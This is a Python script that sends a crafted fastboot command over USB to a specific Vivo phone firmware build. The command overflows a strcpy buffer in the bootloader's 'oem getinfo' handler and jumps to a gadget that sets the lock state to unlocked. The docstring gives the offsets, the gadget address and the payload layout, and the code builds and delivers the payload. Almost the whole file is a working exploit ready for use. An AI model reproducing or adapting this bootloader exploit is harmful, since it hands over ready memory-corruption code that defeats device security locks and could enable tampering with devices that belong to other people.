#!/usr/bin/env python3
"""VivoFire payload sender for PD2230K 13.0.23.18.W10 (LK build 20261112105532).

Use on a PC or rooted Termux with pyusb, or use the VivoFire.apk on an unrooted
Android USB-host phone.

Payload facts (derived from the matching lk.img):
  - fastboot command buffer 64 bytes raw (usb_read 0x40, no length prefix)
  - command prefix registered: "oem getinfo" (11 bytes) + 2 spaces
  - handler 0x2dfac -> strcpy(0x3a820) into sp+0x18, saved LR at +44
  - gadget 0x71444: movs r0,#3; bl 0x246c4 (set lock state = 3 "unlocked")
  - Thumb VA 0x48271245 -> LE 45 12 27 48
"""
import sys

PREFIX = b"oem getinfo" + b"  "
GADGET = bytes([0x45, 0x12, 0x27, 0x48])

PAYLOADS = {
    "ctrl35": PREFIX + b"A" * 35,                        # 48 B lossless check
    "fire":   PREFIX + b"A" * 44 + GADGET + b"AAA",      # 64 B
    "getvar_unlocked": b"getvar:unlocked",               # verify (raw)
    "getvar_secure":   b"getvar:secure",
}

def raw_send(payload: bytes, timeout_ms: int = 3000) -> None:
    import usb.core, usb.util
    dev = usb.core.find(idVendor=0x0e8d, idProduct=0x201c)
    if dev is None:
        raise SystemExit("fastboot device 0e8d:201c not found")
    try:
        dev.set_configuration()
    except Exception:
        pass
    cfg = dev.get_active_configuration() if hasattr(dev, "get_active_configuration") else dev[0]
    intf = cfg[(0, 0)]
    usb.util.claim_interface(dev, intf)
    ep_out = next(e for e in intf if usb.util.endpoint_direction(e.bEndpointAddress) == usb.util.ENDPOINT_OUT)
    ep_in = next((e for e in intf if usb.util.endpoint_direction(e.bEndpointAddress) == usb.util.ENDPOINT_IN), None)
    n = dev.write(ep_out.bEndpointAddress, payload, timeout_ms)
    print("OUT", n, "/", len(payload))
    if ep_in is not None:
        try:
            resp = dev.read(ep_in.bEndpointAddress, 512, timeout_ms)
            b = bytes(resp)
            print("IN", len(b), b.hex())
            print("ASCII:", "".join(chr(c) if 32 <= c < 127 else "." for c in b))
        except Exception as e:
            print("IN read failed:", e)
    usb.util.release_interface(dev, intf)

if __name__ == "__main__":
    mode = sys.argv[1] if len(sys.argv) > 1 else "list"
    if mode == "list":
        for k, v in PAYLOADS.items():
            print(f"{k:16s} {len(v):2d}B  {v.hex()}")
    elif mode in PAYLOADS:
        p = PAYLOADS[mode]
        print(f"mode={mode} len={len(p)} hex={p.hex()}")
        if "--dry" not in sys.argv:
            raw_send(p)
    else:
        raise SystemExit("usage: fb_fire.py [ctrl35|fire|getvar_unlocked|getvar_secure|list] [--dry]")
